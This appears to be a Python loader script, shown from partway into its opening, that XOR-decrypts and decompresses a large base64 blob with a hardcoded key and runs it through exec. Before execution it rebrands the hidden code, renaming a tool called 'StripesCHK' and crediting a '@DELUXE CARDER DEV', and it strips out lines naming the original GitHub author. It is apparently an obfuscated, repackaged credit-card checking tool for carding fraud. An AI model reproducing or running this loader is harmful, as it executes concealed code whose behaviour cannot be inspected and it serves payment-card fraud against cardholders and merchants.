    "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"
    "qQofHo="
)

KEY = base64.b64decode("a97uqiastyVIprTkDLTZd64X1CM86Z6b4jFtgDgJEDo=")

def xor_bytes(data, key):
    klen = len(key)
    return bytes(b ^ key[i % klen] for i, b in enumerate(data))

def patch_and_run():
    try:
      
        decoded = base64.b64decode(ENCRYPTED_DATA)
        plain = zlib.decompress(xor_bytes(decoded, KEY))
        
      
        source_code = plain.decode('utf-8', errors='ignore')
        
       
        source_code = source_code.replace("Kian Santang", "DELUXE")
        source_code = source_code.replace("StripesCHK", "Meduza VIP DLX CHK VIP")
        source_code = source_code.replace("2026-01-16", "2026-01-20")
        source_code = source_code.replace("Kian Santang DEV", "@DELUXE CARDER DEV")
        source_code = source_code.replace("@xqndrs", "@deluxebxba")
        
       
        if "GitHub" in source_code:
            lines = source_code.splitlines()
            source_code = "\n".join([l for l in lines if "GitHub" not in l and "KianSantang777" not in l])

       
        code = compile(source_code, "<run>", "exec")
        
        g = {
            "__name__": "__main__",
            "__file__": "<run>",
        }
        
       
        exec(code, g)

    except Exception as e:
        print("loader error:", e)
        sys.exit(1)

if __name__ == "__main__":
    patch_and_run()